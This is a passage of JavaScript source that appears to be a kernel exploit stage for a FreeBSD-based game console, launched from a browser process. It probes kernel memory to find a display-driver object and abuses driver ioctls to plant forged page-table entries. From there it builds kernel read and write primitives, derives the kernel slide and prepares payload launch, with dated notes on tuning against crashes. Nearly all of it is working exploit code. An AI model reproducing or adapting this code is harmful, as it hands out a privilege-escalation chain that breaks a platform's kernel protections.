            ee = ptEntry(page, Number((lnk >> BigInt(39 - 9 * lev)) & 0x1ffn));
            if (!ptPresent(ee))
                throw new Error("krw-pt-derive-walk-not-present-" + lev + "-" + hex64(ee));
            if (lev === 3) { wpa = (ee & ENTRY_MASK) + (lnk & 0xfffn); break; }
            if (ptLarge(ee)) {
                if (lev === 1) wpa = (ee & ENTRY_MASK) + (lnk & (PT_GIB - 1n));
                else if (lev === 2) wpa = (ee & ENTRY_MASK) + (lnk & 0x1fffffn);
                else throw new Error("krw-pt-derive-walk-large-" + lev);
                break;
            }
            w = ee & ENTRY_MASK;
        }
        /* the walk must come out at the proven place itself: phys IS the
         * physical address of link (the pool plus the link's gigabyte
         * remnant), so the tables mapping link there is the present
         * kernel-image mapping, proven both ways */
        if (wpa !== phys)
            throw new Error("krw-pt-derive-walk-place-" + hex64(wpa));
        pool = phys >= PT_POOL2 || cr3 >= PT_POOL2 ? "second" : "first";
        return Object.freeze({slide: lnk - LINK_BASE_1422, link: lnk, kernphys: phys,
            m1: m1, canary: guard, pm4: pm4, cr3: cr3, cr3Raw: u64(kk, 8),
            page: kpb, dmSlot: slot, dmIdx: dmi, walked: 1, pool: pool, runs: layout});
    }

    async function run(proven, options, onStep) {
        /* the image signature's place follows the firmware the proof names */
        if (proven && PT_SIG_BY_FW[proven.firmware]) {
            PT_SIG_OFF = PT_SIG_BY_FW[proven.firmware][0];
            PT_SIG_INPAGE = PT_SIG_BY_FW[proven.firmware][1];
        }
        var core = await root.WK1423ProbeCore.open(proven, options, onStep);
        var emit = core.emit, call = core.call, callPolled = core.callPolled,
            scan = core.scan, oneProbe = core.oneProbe, dceOp = core.dceOp,
            sleep = core.sleep, brief = core.brief, put64 = core.put64, get64 = core.get64,
            put32 = core.put32, putBytes = core.putBytes, putHex = core.putHex,
            bytes = core.bytes, view = core.view, base = core.base, at = core.at,
            OFF = core.OFF, UC = core.UC, SYS = core.SYS, CMD_HANDLE = core.CMD_HANDLE,
            DCE_PATH = core.DCE_PATH, DCE_RECORD = core.DCE_RECORD,
            ptAlias = core.ptAlias, selfSlot = core.selfSlot, libkernel = core.libkernel;
        var MAP_RW = 3n, MAP_ANON_FIXED = 0x1012n, MAP_ANON_ANY = 0x1002n;
        /* The kernel's map code refuses a mapping that is not wholly below
         * HIGH_LIMIT unless the flags carry 0x2000; with it a browser-type
         * process maps from 1 TiB up to 8 TiB and the pages are usable (seen
         * on the console, 29 November 2026; above 8 TiB the call answers but
         * the memory cannot be used). An object above 2 GiB aims the writes
         * at table pages of the slots at and above 1 TiB, so those regions
         * are mapped with the flag. */
        var HIGH_LIMIT = 0xfc00000000n, MAP_HIGH = 0x2000n;
        /* a private anonymous mapping at exactly va, with the flag when va is
         * not below the limit */
        function mmapFixed(va, len) {
            return call(SYS.mmap, [va, len, MAP_RW,
                va >= HIGH_LIMIT ? MAP_ANON_FIXED | MAP_HIGH : MAP_ANON_FIXED, -1n, 0n]);
        }
        var stopReason = null, stopDetail = null;
        var fd = null, handle = null, ftAlive = false, pipeR = null, pipeW = null;
        var port = -1, object = null, plans = [], hitHint = false, fineSeen = {runs: 0, own: 0}, objectGuess = 0;
        /* a guessed object: how many steps further on it may lie (one or two) */
        var guessSteps = 0;
        /* how many 16 KiB steps BELOW the place the search named the object
         * may begin (0: never; 3 on a console whose object lies above 2 GiB) */
        var negSteps = 0;
        /* the other places the object may have, in the order they are asked
         * for: one and two steps further on, then one, two and three steps
         * back */
        function shiftList() {
            var out = [], on;
            for (on = 1; on <= guessSteps; on += 1) out.push(on);
            for (on = 1; on <= negSteps; on += 1) out.push(-on);
            return out;
        }
        function shiftLabel(on) {
            return on < 0 ? "read-onn" + (-on) + "-" : on === 1 ? "read-on-" : "read-on" + on + "-";
        }
        var slide = 0n, link = LINK_BASE_1422;
        var creates = 0, blasts = 0, refused = 0, lastRefusal = null;
        var regions = [];                  /* [address, length] mapped for the table pages */
        var owner = {};                    /* table page (hex) -> page, a mapping of ours at its start */
        var blasted = [0, 0, 0, 0], lastPte = [null, null, null, null];
        var cycle = 0, usedIn = [0, 0, 0, 0], pinned = -1, resets = 0;
        /* What happens to the node a write leaves on the driver's list, from
         * the moment the write has returned:
         *  "destroy": the object is destroyed at once (the driver takes its
         *      list apart in this process only) and a fresh one is made
         *      before the next write. Until the kernel's memory can be
         *      written.
         *  "keep": nothing yet (the one write through which the kernel's
         *      memory is first read and written: its object must stay).
         *  "restore": the list's head is put back by hand to what it was
         *      before the write.
         * (29 November 2026: on a fat three of seven boots ended in the
         * first write of all. The driver walks an object's list from other
         * threads as well: when the system software changes the display
         * layout (FUN_ffffffff806e51f0, "resume_pre_all"), when a pending
         * object is resumed (FUN_ffffffff806e5710) and when a port is set
         * again (FUN_ffffffff80503980, FUN_ffffffff805041a0), each node
         * being read at +0x10500 and +0x10510. The node of a write is an
         * address of the self-map slot: a table page of this process only,
         * so in any other thread it is a page fault. So no node stays on a
         * list longer than the write itself.) */
        var linkMode = "destroy", keptNodes = 0, unlinks = {destroy: 0, restore: 0, bad: 0};
        /* tracing: one line per syscall for the first writes, so that a
         * console that dies tells which operation it died in. The page waits
         * for every line (about 7 ms), so there are few: every syscall of the
         * first cycle of writes (plants 0 to 4), then, while the write's
         * number is at most thirty-two (the fourteen candidates of the first
         * reply's pointer, those of a second reply's and what lies between),
         * one line before each write of the driver and one before each
         * further cycle, and nothing after that, for what is left by then has
         * run a dozen times. The first write keeps its "write-done" line: the
         * page takes from it that a driver write was made, and says so until
         * the repair is done. */
        var plantCount = 0;
        var TRACE_SYSCALLS = 4, TRACE_MARKS = 32;
        var pml4Bytes = null, pdPa = 0n, pmapKva = 0n;
        var kcache = {};
        var vP = 0n, slots = [];
        var extra = {creates: 0, blasts: 0, refused: 0, cycles: 0, resets: 0,
            kernelReadProven: 0, kernelWriteProven: 0, kernelReadWriteProven: 0,
            pageTablesControlled: 0, repaired: 0, clean: 0};

        async function trace(plant, label, value) {
            if (plant <= TRACE_SYSCALLS)
                await emit("T", Object.freeze({n: plant, s: label, r: value}));
        }
        /* one line before an operation that is repeated: the write's number,
         * the page it maps and the handle, enough to tell which one a console
         * that died was in */
        async function mark(plant, label, value) {
            if (plant <= TRACE_MARKS)
                await emit("T", Object.freeze({n: plant, s: label, r: value}));
        }
        async function fullScan(samples, label) {
            var r = await scan(samples, label, 1200000);
            if (r.done !== samples.length) throw new Error("krw-scan-incomplete-" + label);
            return r.out;
        }
        /* The port the object is made on. A port is one of two kinds (the
         * driver decides by the display layout): on a "float" port an object
         * is registered at once; on a "real" one the driver brings a display
         * pipeline up for it and waits for it (FUN_ffffffff806e2760: as long
         * as 100 ms), and its per-frame work then walks the object's list of
         * nodes, in the thread of the display interrupt, where this process's
         * self-map addresses are a fault. (29 November 2026: on a fat, whose
         * port 1 is a real one, six of eleven boots ended in the first write
         * of all, whose node is the first on the list; on a Pro, whose port 1
         * is a float one (its create answers in 10 ms, the fat's in 150),
         * none ever did.) So: port 1 first, as ever; when its create answers
         * slowly the object is destroyed and the other ports are asked until
         * one answers quickly; when none does, the first that accepted, as
         * before. Asked once: the port is kept for the run.
         * The order is the page's to give (options.portOrder: a list of whole
         * port numbers 0..6, the server's --ports): it is asked in as given,
         * the rule of the float port unchanged, so that the fat's other ports
         * can be tried first without a code change for each experiment.
         * Anything else, a list with another kind of entry in it too, is the
         * order the stage always had. The OBJECT rows tell which order was
         * in force. */
        var DEFAULT_PORT_ORDER = [1, 6, 4, 5, 3, 2, 0], FLOAT_CREATE_MS = 30;
        function portOrderOf(given) {
            var i;
            if (!Array.isArray(given) || given.length === 0) return DEFAULT_PORT_ORDER.slice();
            for (i = 0; i < given.length; i += 1)
                if (typeof given[i] !== "number" || !isFinite(given[i]) || given[i] !== Math.floor(given[i]) ||
                        given[i] < 0 || given[i] > 6)
                    return DEFAULT_PORT_ORDER.slice();
            return given.slice();
        }
        var PORT_ORDER = portOrderOf(options.portOrder);
        /* The ports the writes are made from when the object lies above
         * 2 GiB (every console of the other model places it there): the
         * float ones first, port 1 last. On port 1 the driver makes our
         * object the port's current one when the system software has left
         * the port (FUN_ffffffff80501d00), and the system's own display
         * ioctls (a mode set, a change of the layout) then walk that
         * object's list of nodes in their own thread, where our node is a
         * fault. A float port has no such place: the object is put into one
         * of the port's float slots (FUN_ffffffff80501a60) and nothing of
         * the system's looks at it. (29 November 2026: 15 of the first 19
         * writes on such a console were a panic; the Pro, whose object lies
         * below 2 GiB, keeps port 1 as before.) The object is looked for on
         * port 1 as before (no write is made while it is looked for), and
         * made again on the other port before the first write, at the same
         * address; when it is not there, port 1 is taken as before. */
        var HIGH_PORT_ORDER = [6, 4, 3, 2, 1];
        var portKind = "", lastCreateMs = -1, portTried = [];
        var clockNow = typeof performance === "object" && performance && typeof performance.now === "function" ?
            function () { return performance.now(); } : function () { return Number(new Date()); };
        /* How long the console has been up, in whole seconds, and who said
         * so: {seconds, source, why}, the seconds null and the source null
         * when nobody answered, and why then says what went wrong. Three
         * ways, each asked only when the one before it did not answer; the
         * first run on the console shows which one answers there (the READY
         * row names it and what it counted), for none of the three has been
         * seen answer on a console yet.
         * The first way is the kernel's monotonic clock, asked for with
         * clock_gettime (232 in FreeBSD 9 amd64's table, the one every other
         * number here comes from; clock 4 is CLOCK_MONOTONIC), which writes
         * a timespec of two 64-bit words, the seconds first. The worker
         * issues a syscall only through its table of the kernel library's
         * wrappers (native_worker_1423.js), and takes the number as a plain
         * number, like every other here. 232 is not in that table: on the
         * console the worker refuses the call before the kernel sees it (it
         * throws, and nothing of the worker is touched), so the way is kept
         * for a launcher that has the wrapper.
         * The second way is the kernel's kern.boottime ({1, 21} of sysctl,
         * 202, a number the launcher issues, asked as the leaf step asks
         * its leaves): the time of the day at which the console was booted,
         * as a timeval of two 64-bit words, seconds and microseconds; the
         * time of the day now, less that, is how long the console has been
         * up. It is how FreeBSD's own uptime utility counts, and so it goes
         * by the time of the day: in FreeBSD a stepping of the clock moves
         * kern.boottime with it, and the time since the boot it names stays
         * what it was; the console's kernel is FreeBSD's. A step that did
         * not move it would make the wait shorter or longer by the step, and
         * never past the cap of the settle gate, below.
         * The third way asks nothing of the kernel: the server that gives
         * the page counts for itself. A console asks it for /netstart/icst
         * when its network comes up after the boot, and from then on the
         * page it serves carries in its boot-age marker (WK1423BootAgo) how
         * many seconds have passed since; the page hands that on as
         * options.bootAge with the moment of its own loading,
         * options.pageLoadedAt, and the count moves on with the time of the
         * day from that moment. It says nothing when the address never
         * asked since the server ran (the marker stays null), and it is
         * right only while that server has been the one asked.
         * The two ways that ask the kernel write their sixteen bytes into
         * the buffer's query area, which nothing else uses: zeroed before
         * the call and read right after it. A boot time of zero, a count
         * that is negative, and one of more than four hundred days are not
         * believed. When no way answers nothing is waited for (the settle
         * gate, below). */
        var CLOCK_GETTIME = 232, CLOCK_MONOTONIC = 4n, SYSCTL_NUMBER = 202;
        function countUnknown(why) {
            return Object.freeze({seconds: null, source: null, why: why});
        }
        function thrownText(error) {
            return String(error && error.message ? error.message : error).slice(0, 60);
        }
        async function clockCount() {
            var r, s;
            put64(OFF.dceQuery, 0n);
            put64(OFF.dceQuery + 8, 0n);
            try {
                r = await call(CLOCK_GETTIME, [CLOCK_MONOTONIC, at(OFF.dceQuery)]);
            } catch (error) {
                return countUnknown("refused-" + thrownText(error));
            }
            if (!r.ok) return countUnknown("errno-" + r.errno);
            s = get64(OFF.dceQuery);
            if (s >= 0x8000000000000000n) return countUnknown("negative");
            return Object.freeze({seconds: Number(s), source: "clock_gettime", why: null});
        }
        async function boottimeCount() {
            var q = Number(base + BigInt(OFF.dceQuery)), w, sec, usec, up;
            bytes.fill(0, q, q + 0x28);
            view.setUint32(q, 1, true);                      /* {1, 21}: kern.boottime */
            view.setUint32(q + 4, 21, true);
            view.setBigUint64(q + 0x20, 16n, true);          /* room for a timeval */
            try {
                w = await call(SYSCTL_NUMBER, [at(OFF.dceQuery), 2n, at(OFF.dceQuery + 0x10),
                    at(OFF.dceQuery + 0x20), 0n, 0n]);
            } catch (error) {
                return countUnknown("refused-" + thrownText(error));
            }
            if (!w.ok || w.rawReturn !== 0n)
                return countUnknown(w.ok ? "ret-" + hex64(w.rawReturn) : "errno-" + w.errno);
            sec = view.getBigUint64(q + 0x10, true);
            usec = view.getBigUint64(q + 0x18, true);
            if (sec === 0n) return countUnknown("zero");
            up = Math.floor((Date.now() - (Number(sec) * 1000 + Number(usec) / 1000)) / 1000);
            if (up < 0) return countUnknown("ahead-" + up);
            if (up > 400 * 86400) return countUnknown("absurd-" + up);
            return Object.freeze({seconds: up, source: "kern.boottime", why: null});
        }
        /* the server's count: what it said of the console's boot when it
         * gave the page, moved on by the time of the day since the page was
         * loaded */
        function bootAgeCount() {
            var up;
            if (typeof options.bootAge !== "number" || !isFinite(options.bootAge) ||
                    typeof options.pageLoadedAt !== "number" || !isFinite(options.pageLoadedAt))
                return countUnknown("not-given");
            up = Math.floor(options.bootAge + (Date.now() - options.pageLoadedAt) / 1000);
            if (up < 0) return countUnknown("ahead-" + up);
            if (up > 400 * 86400) return countUnknown("absurd-" + up);
            return Object.freeze({seconds: up, source: "server boot age", why: null});
        }
        /* the count: the first way that answers. When none does, why says
         * of each what went wrong, in their order */
        async function uptime() {
            var got = await clockCount(), why = "clock: " + got.why;
            if (got.seconds !== null) return got;
            got = await boottimeCount();
            if (got.seconds !== null) return got;
            why += "; kern.boottime: " + got.why;
            got = bootAgeCount();
            if (got.seconds !== null) return got;
            return countUnknown(why + "; server: " + got.why);
        }
        async function makeOn(p) {
                var r0 = Number(base + BigInt(OFF.dceReq));
                bytes.fill(0, r0, r0 + 0x20);
                put32(OFF.dceReq, 1);
                put32(OFF.dceReq + 4, p);
                put32(OFF.dceReq + 8, 0);
                put32(OFF.dceReq + 0xc, 8);
                put64(OFF.dceReq + 0x10, at(OFF.dceOut));
                put64(OFF.dceReq + 0x18, 0n);
                put64(OFF.dceOut, 0n);
                var began = clockNow();
                var made = await call(SYS.ioctl, [fd, CMD_HANDLE, at(OFF.dceReq)]);
                lastCreateMs = Math.round(clockNow() - began);
                creates += 1;
                if (made.ok && made.rawReturn === 0n) {
                    var h = get64(OFF.dceOut) & 0xffffffffn;
                    if (h !== 0n) { handle = h; ftAlive = true; }
                }
                return ftAlive;
        }
        async function createObject() {
            if (ftAlive) { await dceOp(fd, 1, handle, 0, 0n, 0n); ftAlive = false; handle = null; }
            if (port >= 0) { await makeOn(port); return ftAlive; }
            var slow = -1, t;
            for (t = 0; t < PORT_ORDER.length && port < 0; t += 1) {
                if (!(await makeOn(PORT_ORDER[t]))) continue;             /* busy, or no such port */
                portTried.push([PORT_ORDER[t], lastCreateMs]);
                if (lastCreateMs < FLOAT_CREATE_MS) { port = PORT_ORDER[t]; portKind = "float"; break; }
                if (slow < 0) slow = PORT_ORDER[t];
                await dceOp(fd, 1, handle, 0, 0n, 0n);                   /* a real port: tried further on */
                ftAlive = false; handle = null;
            }
            if (port < 0 && slow >= 0) {
                await makeOn(slow);
                port = slow; portKind = "real";
            }
            extra.portKind = portKind;
            extra.portTried = portTried.slice();
            return ftAlive;
        }
        var lastGone = null;
        async function dropObject() {
            if (!ftAlive) return null;
            var gone = await dceOp(fd, 1, handle, 0, 0n, 0n);
            ftAlive = false;
            handle = null;
            lastGone = gone;
            return gone;
        }
        /* An object of ours: made when the one before was destroyed with its
         * node. It must be exactly where the others were: every eighth step
         * is asked at once. */
        async function ensureObject() {
            if (ftAlive) return true;
            if (!(await createObject())) throw new Error("krw-no-object-again");
            if (port !== 1 && !(await objectAlive(object))) {
                /* not where the search found it: the first port again */
                await dropObject();
                port = -1; portKind = "";
                PORT_ORDER = [1];
                extra.portAgain = 1;
                if (!(await createObject())) throw new Error("krw-no-object-again");
            }
            if (!(await objectAlive(object))) throw new Error("krw-object-moved");
            return true;
        }
        /* The node of a write taken off the object's list by hand: the list's
         * head (+0x40) put back to `head`, and read back. Not done after
         * four tries: the object is destroyed instead. */
        async function unlinkNode(head, n, p) {
            var back = -1n, t;
            for (t = 0; t < 4 && back !== head; t += 1) {
                try {
                    await kwrite64(object + 0x40n, head);
                    back = await kread64(object + 0x40n);
                } catch (error) {}
            }
            if (back === head) {
                unlinks.restore += 1;
                await mark(n, "node-off-" + p.j, hex64(head));
                return 1;
            }
            unlinks.bad += 1;
            await dropObject();
            await mark(n, "node-off-" + p.j, "not-done-" + hex64(back) + "-object-destroyed");
            return 0;
        }
        /* The object is where `at2` says: mapped well inside its bytes. */
        async function objectAlive(at2) {
            if (handle === null) return false;
            var inside = [0x1000n, 0xc0000n], i, r;
            for (i = 0; i < inside.length; i += 1) {
                r = await oneProbe(at2 + inside[i]);
                if (r.cls !== 1) return false;
            }
            return true;
        }
        /* The object must be exactly where a hint says: mapped well inside
         * its 0xdd330 bytes and not beyond them. */
        async function objectInPlace(at2) {
            if (handle === null) return false;
            var inside = [0x1000n, 0x40000n, 0x80000n, 0xc0000n], i, r;
            for (i = 0; i < inside.length; i += 1) {
                r = await oneProbe(at2 + inside[i]);
                if (r.cls !== 1) return false;
            }
            r = await oneProbe(at2 + 0xe1000n);
            if (r.cls !== 0) return false;
            return (await oneProbe(at2 - 0x3000n)).cls === 0;
        }
        /* A fresh object at a hinted place: true only when it lies exactly
         * there (mapped well inside its bytes and not beyond them). */
        async function hinted(at2) {
            object = at2;
            if ((await createObject()) && (await objectInPlace(object))) return true;
            await dropObject();
            return false;
        }
        /* Where the driver placed its object on every boot logged so far: in
         * each of the 66 sessions that record its place (the earlier logged
         * runs) between 0x66e00000 and 0x76800000 above the start of the kernel map,
         * at 55 different places, so no list of hints covers them. A cell of
         * the coarse grid in which the object lies is a fresh cell (the page
         * of the grid there is the object's), and those cells are all the
         * fine pass needs: so the coarse passes are made over this band
         * first, a seventh of the range searched before (1152 probes instead
         * of 8160). The other fresh cells the logs show, down to 0x4ee80000,
         * are allocations of four pages made with the object; outside the band
         * they are not searched, which leaves the fine passes at 281 probes
         * instead of 530 to 779. When no page appears in the band, the hints
         * are tried (they never matched in those 66 sessions, and each miss
         * costs a create and a destroy), then the range above 2 GiB, and
         * then the whole range as before (findObject). The model passes its
         * own band through options.objectBand. */
        var OBJECT_BAND = [0x66000000n, 0x78000000n];
        /* The kernel maps the object's pages when the ioctl returns: on the
         * console the two probes that follow every new object of every cycle
         * find them at once (no session of the 69 ended with krw-object-moved).
         * No log shows how soon they go when the object is destroyed, so a
         * page of them is asked before the pass that needs them gone, and
         * waited for as before while it is still there. The waits the stage
         * made before every scan (1.1 s in all) are now made only when a
         * scan shows the pages late, each at most as long as before: WAIT_MAP
         * when nothing appears in a coarse pass, WAIT_STEP at a time while
         * the run in the fine pass is shorter than the object, WAIT_UNMAP
         * while a page is still there after the destroy, WAIT_BACK while a
         * page is missing after the object is made again. A scan made too
         * early can only see fewer of the object's pages, and fewer is never
         * taken for the object: the fine pass needs a whole run of
         * OBJECT_STEPS steps that are mapped with the object and gone
         * without it. */
        var WAIT_STEP = 100, WAIT_MAP = 400, WAIT_UNMAP = 400, WAIT_BACK = 300;
        /* The cells that changed from unmapped to mapped between two passes. */
        function freshCells(before, after) {
            var fresh = [], i;
            for (i = 0; i < after.length; i += 1)
                if (after[i] === 1 && before[i] !== 1) fresh.push(i);
            return fresh;
        }
        /* The coarse passes over [lo, hi): the cells of the grid there, and
         * which of them changed from unmapped to mapped when the object was
         * made. The second pass is made at once; when no page has appeared
         * the 400 ms waited before is waited and the pass made once more
         * (nothing appearing is also what an object outside the range looks
         * like, and that must not cost more than before). The object is
         * alive when this returns. */
        async function coarsePass(lo, hi, label) {
            var coarse = [], offs = [], o, before, after;
            for (o = lo; o < hi; o += SEARCH_GRID) {
                offs.push(o);
                coarse.push(KMAP + o + 0x1000n);
            }
            before = await fullScan(coarse, label + "-before");
            if (!(await createObject())) throw new Error("krw-no-object");
            after = await fullScan(coarse, label + "-alive");
            if (freshCells(before, after).length === 0) {
                await sleep(WAIT_MAP);
                after = await fullScan(coarse, label + "-late");
            }
            return {offs: offs, fresh: freshCells(before, after)};
        }
        /* The fine passes around the fresh cells of a coarse pass. The object
         * is 56 steps of 16 KiB: a fine pass there, repeated with the object
         * destroyed, shows exactly which pages are the object's own (they
         * disappear); creating it again must bring exactly those pages back.
         * Returns the object's address, the object alive, when exactly one run
         * of the object's length is found; null, the object destroyed, when
         * there is none or more than one (what the passes saw is left in
         * fineSeen). */
        async function fineObject(offs, fresh) {
            var fineOff = [], f, d, o, key, seen = {}, i, moved;
            for (f = 0; f < fresh.length; f += 1)
                for (d = -124; d <= 124; d += 1) {
                    o = offs[fresh[f]] + BigInt(d) * 0x4000n;
                    if (o < SEARCH_LO || o >= HIGH_HI) continue;
                    key = hex64(o);
                    if (seen[key]) continue;
                    seen[key] = 1;
                    fineOff.push(o);
                }
            fineOff.sort(byValue);
            var fine = fineOff.map(function (fo) { return KMAP + fo + 0x1000n; });
            /* the longest run of mapped steps that holds one of the fresh
             * cells, as a with-scan shows it: {at, len}, the object's when
             * the object is there whole */
            function holdOf(withIt) {
                var best = {at: 0, len: 0}, f2, at, end;
                for (f2 = 0; f2 < fresh.length; f2 += 1) {
                    at = fineOff.indexOf(offs[fresh[f2]]);
                    if (at < 0 || withIt[at] !== 1) continue;
                    while (at > 0 && withIt[at - 1] === 1) at -= 1;
                    end = at + 1;
                    while (end < fine.length && withIt[end] === 1) end += 1;
                    if (end - at > best.len) best = {at: at, len: end - at};
                }
                return best;
            }
            var withIt = await fullScan(fine, "fine-with"), wait;
            /* pages that come late are waited for: the scan is made again
             * after WAIT_STEP while the run is shorter than the object */
            for (wait = 0; wait < WAIT_MAP && holdOf(withIt).len < OBJECT_STEPS; wait += WAIT_STEP) {
                await sleep(WAIT_STEP);
                withIt = await fullScan(fine, "fine-with-late");
            }
            var hold = holdOf(withIt);
            await dropObject();
            /* the first and the last page of that run are asked at once:
             * gone, the kernel took them back with the ioctl; still mapped,
             * WAIT_UNMAP is waited as before */
            if (hold.len > 0 && ((await oneProbe(fine[hold.at])).cls === 1 ||
                    (await oneProbe(fine[hold.at + hold.len - 1])).cls === 1)) await sleep(WAIT_UNMAP);
            var withoutIt = await fullScan(fine, "fine-without");
            var runs = [], start = -1, mine;
            for (i = 0; i <= fine.length; i += 1) {
                mine = i < fine.length && withIt[i] === 1 && withoutIt[i] !== 1;
                if (mine && start < 0) start = i;
                if (!mine && start >= 0) { runs.push([start, i - start]); start = -1; }
            }
            var own = runs.filter(function (r) { return r[1] === OBJECT_STEPS; }), how = "exact", s2;
            if (own.length === 0) {
                /* Another allocation of the driver's may lie next to the
                 * object and live and die with it: the run is longer than
                 * the object then. The object is the OBJECT_STEPS steps of
                 * such a run that start on a 2 MiB line, where the kernel
                 * has placed it on every boot so far. Only when that names
                 * one place is it taken; anything else is not guessed. */
                for (i = 0; i < runs.length; i += 1)
                    for (s2 = 0; s2 + OBJECT_STEPS <= runs[i][1]; s2 += 1)
                        if ((fineOff[runs[i][0] + s2] & 0x1fffffn) === 0n)
                            own.push([runs[i][0] + s2, OBJECT_STEPS]);
                how = "aligned";
                /* One or two pages more than the object and no 2 MiB line in
                 * the run: seen on a fresh account of the console (27 November
                 * 2026), where the driver puts the object half a mebibyte past
                 * the line with one page of its own next to it, and with two
                 * next to it on two fats (29 November 2026). The object is the
                 * run's first OBJECT_STEPS steps, or one or two steps further
                 * on; the first write tells which (plant, below), so the first
                 * is taken as a guess and the others asked for in turn. */
                if (own.length === 0) {
                    var long = runs.filter(function (r) { return r[1] === OBJECT_STEPS + 1 || r[1] === OBJECT_STEPS + 2; });
                    if (long.length === 1) {
                        own.push([long[0][0], OBJECT_STEPS]);
                        how = "guessed";
                        objectGuess = 1;
                        guessSteps = Number(long[0][1] - OBJECT_STEPS);
                    }
                }
            }
            await emit("SEARCH", Object.freeze({fine: fine.length, runs: runs.length,
                runLengths: Object.freeze(runs.map(function (r) { return r[1]; })),
                own: own.length, how: how, starts: Object.freeze(own.map(function (r) {
                    return hex64(KMAP + fineOff[r[0]]); }))}));
            fineSeen.runs = runs.length;
            fineSeen.own = own.length;
            if (own.length !== 1) return null;
            var found = KMAP + fineOff[own[0][0]];
            if (!(await createObject())) throw new Error("krw-no-object-again");
            /* the object must be exactly where it was found: every eighth
             * step is asked at once, and again after WAIT_STEP while a page
             * is late (at most WAIT_BACK in all) */
            for (wait = 0; ; wait += WAIT_STEP) {
                for (moved = 0, i = 0; i < OBJECT_STEPS && moved === 0; i += 8)
                    if ((await oneProbe(found + BigInt(i) * 0x4000n + 0x1000n)).cls !== 1) moved = 1;
                if (moved === 0) break;
                if (wait >= WAIT_BACK) throw new Error("krw-object-moved");
                await sleep(WAIT_STEP);
            }
            return found;
        }
        /* Full search. The coarse passes are made over the band first. When
         * what appears there is not the object (no fresh cell, or no single
         * run of the object's length among the pages that appeared), the
         * hints are tried, then the range above 2 GiB (every console of the
         * other model places the object there, and the pass below it costs
         * five seconds there), then the whole range as before; all of them
         * ending without the object is an error, as it always was. */
        async function findObject(hints) {
            var band = Array.isArray(options.objectBand) && options.objectBand.length === 2 &&
                    typeof options.objectBand[0] === "bigint" && typeof options.objectBand[1] === "bigint" ?
                    options.objectBand : OBJECT_BAND;
            var pass = await coarsePass(band[0] > SEARCH_LO ? band[0] : SEARCH_LO,
                    band[1] < SEARCH_HI ? band[1] : SEARCH_HI, "coarse-band");
            var fresh = pass.fresh.length > 400 ? [] : pass.fresh, i, fast = false, at = null;
            await emit("SEARCH", Object.freeze({coarse: pass.offs.length, fresh: pass.fresh.length,
                firstFreshHex: fresh.length ? hex64(KMAP + pass.offs[fresh[0]]) : null, where: "band"}));
            if (fresh.length !== 0) at = await fineObject(pass.offs, fresh);
            if (at !== null) return at;
            if (ftAlive) await dropObject();
            await sleep(400);
            for (i = 0; i < hints.length && !fast; i += 1) fast = await hinted(hints[i]);
            await emit("OBJECT", Object.freeze({hints: hints.length,
                atHint: fast ? hex64(object) : null,
                handleHex: handle === null ? null : hex64(handle), port: port,
                portKind: portKind, portOrder: Object.freeze(PORT_ORDER.slice()),
                portTried: Object.freeze(portTried.map(function (x) { return Object.freeze(x); }))}));
            hitHint = fast;
            if (fast) return object;
            pass = await coarsePass(SEARCH_HI, HIGH_HI, "coarse-high");
            await emit("SEARCH", Object.freeze({coarse: pass.offs.length, fresh: pass.fresh.length,
                firstFreshHex: pass.fresh.length ? hex64(KMAP + pass.offs[pass.fresh[0]]) : null, where: "high"}));
            if (pass.fresh.length === 0 || pass.fresh.length > 400) {
                /* Nothing above 2 GiB: some consoles place the object below
                 * it (the Pro does), and the whole range is searched as it
                 * always was. (Above 2 GiB first: every console of the other
                 * model places the object there, 28 and 29 November 2026, and
                 * the pass below it cost five of the nineteen seconds of each
                 * run on such a console. From there the writes are aimed at
                 * table pages of the slots at and above 1 TiB, which the
                 * process maps with MAP_HIGH (see plan and run).) Nothing
                 * found anywhere is the error it always was. The object the
                 * last pass made is destroyed first, and its pages waited for
                 * as before the hints: the passes compare two maps of the
                 * kernel's memory, and it must be in neither before it is
                 * made. */
                if (ftAlive) await dropObject();
                await sleep(400);
                pass = await coarsePass(SEARCH_LO, SEARCH_HI, "coarse");
                await emit("SEARCH", Object.freeze({coarse: pass.offs.length, fresh: pass.fresh.length,
                    firstFreshHex: pass.fresh.length ? hex64(KMAP + pass.offs[pass.fresh[0]]) : null, where: "whole"}));
                if (pass.fresh.length === 0 || pass.fresh.length > 400)
                    throw new Error("krw-object-not-found-0");
            }
            at = await fineObject(pass.offs, pass.fresh);
            if (at === null) throw new Error("krw-object-range-" + fineSeen.runs + "-" + fineSeen.own);
            return at;
        }
        async function blast(p, pte) {
            var rec = DCE_RECORD.slice(0, 0x38 * 2) + hexLE(pte) + DCE_RECORD.slice(0x40 * 2);
            putHex(OFF.dceRec, rec);
            blasts += 1;
            return dceOp(fd, 0x38, handle, 0x60, at(OFF.dceRec), p.index);
        }
        async function readUser(va, count) {
            var w = await call(SYS.write, [pipeW, va, BigInt(count)]);
            if (!w.ok || w.rawReturn !== BigInt(count))
                return {ok: false, why: "write-" + (w.ok ? "short" : w.errno)};
            var r = await call(SYS.read, [pipeR, at(OFF.buf), BigInt(count)]);
            if (!r.ok || r.rawReturn !== BigInt(count))
                return {ok: false, why: "read-" + (r.ok ? "short" : r.errno)};
            var first = Number(base + BigInt(OFF.buf));
            return {ok: true, bytes: new Uint8Array(bytes.subarray(first, first + count))};
        }
        async function writeUser(va, data) {
            var first = Number(base + BigInt(OFF.buf)), i;
            for (i = 0; i < data.length; i += 1) bytes[first + i] = data[i];
            var w = await call(SYS.write, [pipeW, at(OFF.buf), BigInt(data.length)]);
            if (!w.ok || w.rawReturn !== BigInt(data.length))
                return {ok: false, why: "write-" + (w.ok ? "short" : w.errno)};
            var r = await call(SYS.read, [pipeR, va, BigInt(data.length)]);
            if (!r.ok || r.rawReturn !== BigInt(data.length))
                return {ok: false, why: "read-" + (r.ok ? "short" : r.errno)};
            return {ok: true};
        }
        /* Payload launch and payloadout polling must yield to the persistent
         * worker. A newly-created payload thread can outlast the bounded
         * synchronous spin even though its syscall completes normally. */
        async function readUserPolled(va, count) {
            var w = await callPolled(SYS.write, [pipeW, va, BigInt(count)]);
            if (!w.ok || w.rawReturn !== BigInt(count))
                return {ok: false, why: "write-" + (w.ok ? "short" : w.errno)};
            var r = await callPolled(SYS.read, [pipeR, at(OFF.buf), BigInt(count)]);
            if (!r.ok || r.rawReturn !== BigInt(count))
                return {ok: false, why: "read-" + (r.ok ? "short" : r.errno)};
            var first = Number(base + BigInt(OFF.buf));
            return {ok: true, bytes: new Uint8Array(bytes.subarray(first, first + count))};
        }
        async function writeUserPolled(va, data) {
